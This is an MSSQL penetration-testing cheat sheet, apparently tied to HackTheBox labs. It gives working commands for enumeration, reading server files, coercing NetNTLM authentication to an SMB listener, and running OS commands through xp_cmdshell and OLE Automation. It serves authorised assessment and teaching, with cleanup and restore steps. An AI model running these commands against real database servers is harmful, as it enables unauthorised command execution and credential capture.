---
title: "MSSQL Cheat Sheet: Enumeration, Access and Attack Paths"
description: "Choose the next step from the actual SQL permissions: inspect data, list directories, read files, trigger outbound authentication, or execute commands."
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  tags:
    visible: false
---
# MSSQL

**Default ports:** 1433/TCP default instance; 1434/UDP SQL Browser; named instances can use other TCP ports

Choose the next step from the actual SQL permissions: inspect data, list directories, read files, trigger outbound authentication, or execute commands.

## Quick start

{% code title="Bash variables" overflow="wrap" %}
```bash
TARGET=192.0.2.10
PORT=1433
DOMAIN=lab.example
USER=analyst
```
{% endcode %}


{% code title="Connect using SQL authentication or Windows authentication; password is prompted" overflow="wrap" %}
```bash
impacket-mssqlclient "$USER@$TARGET" -port "$PORT"
# Alternative for a domain account:
impacket-mssqlclient "$DOMAIN/$USER@$TARGET" -windows-auth -port "$PORT"
```
{% endcode %}

Run only the authentication form that matches the account. SQL logins and Windows identities are different namespaces.

<details open>

<summary>Identity, permissions and databases</summary>

{% code title="T-SQL: establish the execution context" overflow="wrap" %}
```sql
SELECT @@VERSION AS version, SYSTEM_USER AS login_name, USER_NAME() AS database_user;
SELECT IS_SRVROLEMEMBER('sysadmin') AS is_sysadmin;
SELECT name FROM sys.databases;
SELECT * FROM fn_my_permissions(NULL, 'SERVER');
```
{% endcode %}


{% code title="T-SQL: inspect the selected application database" overflow="wrap" %}
```sql
USE [appdb];
SELECT TABLE_SCHEMA, TABLE_NAME FROM INFORMATION_SCHEMA.TABLES WHERE TABLE_TYPE = 'BASE TABLE';
SELECT COLUMN_NAME, DATA_TYPE FROM INFORMATION_SCHEMA.COLUMNS WHERE TABLE_SCHEMA = 'dbo' AND TABLE_NAME = 'users';
SELECT TOP (10) * FROM dbo.users;
```
{% endcode %}


Replace database, schema and table names with discovered values. Visibility is permission-dependent. An empty or denied result does not prove that no other data exists.

</details>

<details open>

<summary>Directory listing and file reads</summary>

{% code title="T-SQL: list server-side files when execution on xp_dirtree is allowed" overflow="wrap" %}
```sql
EXEC master.sys.xp_dirtree N'C:\inetpub\wwwroot', 1, 1;
```
{% endcode %}


This lists names; it does not return file contents. Manager used those names to locate a backup that was downloadable over HTTP.

{% code title="T-SQL: read a server-side text file with bulk permissions" overflow="wrap" %}
```sql
SELECT BulkColumn FROM OPENROWSET(BULK N'C:\Windows\win.ini', SINGLE_CLOB) AS file_data;
```
{% endcode %}


The SQL login needs the applicable bulk-operation permission and the effective file-access identity must be able to read the path. This is an on-premises SQL Server example; cloud editions have different file sources and restrictions.

</details>

<details open>

<summary>Outbound SMB authentication</summary>

{% code title="Bash: start a dedicated SMB listener on the assessment host" overflow="wrap" %}
```bash
mkdir -p capture
sudo impacket-smbserver AUDIT ./capture -smb2support
```
{% endcode %}


{% code title="T-SQL: request a UNC path on the assessment host" overflow="wrap" %}
```sql
EXEC master.sys.xp_dirtree N'\\192.0.2.20\AUDIT', 1, 1;
```
{% endcode %}


Replace `192.0.2.20` with the reachable listener address. If outbound SMB and the SQL service identity permit it, the listener may receive a NetNTLM challenge-response. This is not an NT hash and cannot be used directly for Pass-the-Hash. Cracking and relay each have additional requirements; Escape demonstrates this branch.

</details>

<details open>

<summary>Command execution: xp_cmdshell</summary>

Requires suitable server configuration rights to enable the feature and permission to execute it. Sysadmins normally run commands as the SQL Server service account; delegated non-admin execution can use a configured proxy.

{% code title="T-SQL: record the original settings before any change" overflow="wrap" %}
```sql
SELECT name, value_in_use FROM sys.configurations WHERE name IN ('show advanced options', 'xp_cmdshell', 'Ole Automation Procedures');
```
{% endcode %}


{% code title="T-SQL: enable if permitted and confirm execution" overflow="wrap" %}
```sql
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
EXEC master.sys.xp_cmdshell 'whoami';
```
{% endcode %}


{% code title="Impacket console alternative; these are client commands, not T-SQL" overflow="wrap" %}
```text
enable_xp_cmdshell
xp_cmdshell whoami
```
{% endcode %}


EscapeTwo uses this path. Once execution is confirmed, use the shared shell/transfer references rather than repeating a full delivery chain here. If it was disabled before the test, restore it with `EXEC sp_configure 'xp_cmdshell', 0; RECONFIGURE;` and restore the original advanced-options value.

</details>

<details open>

<summary>Alternative execution: OLE Automation on Windows</summary>

This is a separate server feature, not a way around missing permissions. It needs OLE Automation enabled, execute rights on the procedures, and an available COM object. The example writes command output to a temporary server-side file.

{% code title="T-SQL: execute a command using WScript.Shell" overflow="wrap" %}
```sql
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'Ole Automation Procedures', 1;
RECONFIGURE;
DECLARE @shell int, @hr int, @exit int;
EXEC @hr = sp_OACreate 'WScript.Shell', @shell OUTPUT;
IF @hr <> 0 THROW 50000, 'COM object creation failed', 1;
EXEC @hr = sp_OAMethod @shell, 'Run', @exit OUTPUT,
    'cmd.exe /c whoami > C:\Windows\Temp\sql-audit.txt', 0, 1;
SELECT @hr AS com_status, @exit AS process_exit_code;
EXEC sp_OADestroy @shell;
```
{% endcode %}


The SQL service account needs write access to that directory. Read the output with an available file-read method above. A zero COM status and process exit code indicate success but do not return stdout. Remove `sql-audit.txt` through the same execution path, then restore OLE Automation and advanced options to their recorded values.

</details>

<details open>

<summary>Impersonation and linked-server context</summary>

{% code title="Impacket console: inspect available trust paths" overflow="wrap" %}
```text
enum_impersonate
enum_links
```
{% endcode %}


{% code title="T-SQL: use an allowed impersonation, verify it, and return" overflow="wrap" %}
```sql
EXECUTE AS LOGIN = 'delegated_login';
SELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin');
REVERT;
```
{% endcode %}


Use an actually impersonable login. Linked-server access depends on its login mapping, data access and RPC settings; discovering a link does not grant remote sysadmin. These are context changes, not automatic privilege escalation.

</details>

## Troubleshooting

| Symptom | Check next |
| --- | --- |
| Login works but xp_cmdshell fails | Inspect execution/configuration rights; continue with directory, data or file operations that the login actually permits. |
| OPENROWSET cannot read the file | Check bulk permission, server-side path, file identity and OS ACLs; xp_dirtree only lists names. |
| UNC request produces no capture | Check outbound TCP/445, service identity, listener reachability and NTLM policy. |
| Commands appear to do nothing in another client | Separate Impacket console helpers from T-SQL; submit DECLARE and its uses in the same batch. |

## References and next steps

- [Microsoft xp_cmdshell behavior and permissions](https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/xp-cmdshell-transact-sql)
- [Microsoft OPENROWSET BULK](https://learn.microsoft.com/en-us/sql/t-sql/functions/openrowset-bulk-transact-sql?view=sql-server-ver17)
- [Microsoft OLE object creation](https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/sp-oacreate-transact-sql)
- [Microsoft OLE Automation configuration](https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/ole-automation-procedures-server-configuration-option)
- [Impacket SQL console implementation](https://github.com/fortra/impacket/blob/master/impacket/examples/mssqlshell.py)
- [xp_cmdshell: EscapeTwo](../hackthebox/windows-easy/escapetwo-hackthebox-writeup.md)
- [Directory listing: Manager](../hackthebox/windows-medium/manager.md)
- [Outbound authentication: Escape](../hackthebox/windows-medium/escape-hackthebox-writeup-mssql-coercion-and-ad-cs-esc1.md)
- [Connection payloads](../cheat-sheets/reverse-shells.md)
- [File transfer methods](../cheat-sheets/post-exploitation.md)
